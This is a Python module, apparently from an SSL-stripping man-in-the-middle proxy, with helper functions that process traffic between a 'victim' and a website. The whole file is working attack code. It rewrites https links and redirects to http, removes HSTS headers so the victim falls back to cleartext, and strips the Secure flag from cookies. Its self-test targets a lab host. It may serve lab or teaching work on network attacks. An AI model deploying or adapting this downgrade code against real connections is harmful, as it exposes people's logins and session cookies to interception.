# Pure functions that change HTTP data. No sockets here, so they are easy to test.
from .config import SITE_HOSTS

HOP_BY_HOP = {
    "connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
    "te", "trailers", "transfer-encoding", "upgrade",
}

# Response headers that would stop the victim from falling back to HTTP
DROP_RESPONSE = {"strict-transport-security", "content-length"} | HOP_BY_HOP

REWRITABLE_TYPES = ("text/", "application/javascript", "application/json")


def to_http(text):
    """Replace https://<site> with http://<site> for every known host."""
    for host in SITE_HOSTS:
        text = text.replace(f"https://{host}", f"http://{host}")
    return text


def remove_secure(cookie):
    """Remove the Secure attribute from a Set-Cookie value."""
    parts = [p for p in cookie.split(";") if p.strip().lower() != "secure"]
    return ";".join(parts)


def clean_request_headers(headers):
    """Headers from the victim -> headers to send upstream."""
    out = []
    for name, value in headers:
        n = name.lower()
        if n in HOP_BY_HOP or n in ("accept-encoding", "host"):
            continue
        out.append((name, value))
    return out


def clean_response_headers(headers):
    """Headers from the server -> headers to send to the victim."""
    out = []
    for name, value in headers:
        n = name.lower()
        if n in DROP_RESPONSE:
            continue
        if n == "location":
            value = to_http(value)
        elif n == "set-cookie":
            value = remove_secure(value)
        out.append((name, value))
    return out


def rewrite_body(body, content_type):
    """Rewrite text bodies. Images and binaries are passed through untouched."""
    if not content_type.startswith(REWRITABLE_TYPES):
        return body
    text = body.decode("utf-8", errors="replace")
    return to_http(text).encode("utf-8")


# Used for testing
if __name__ == "__main__":
    html = b'<a href="https://web.lab/login">login</a>'
    print("[*] before:", html)
    print("[*] after: ", rewrite_body(html, "text/html"))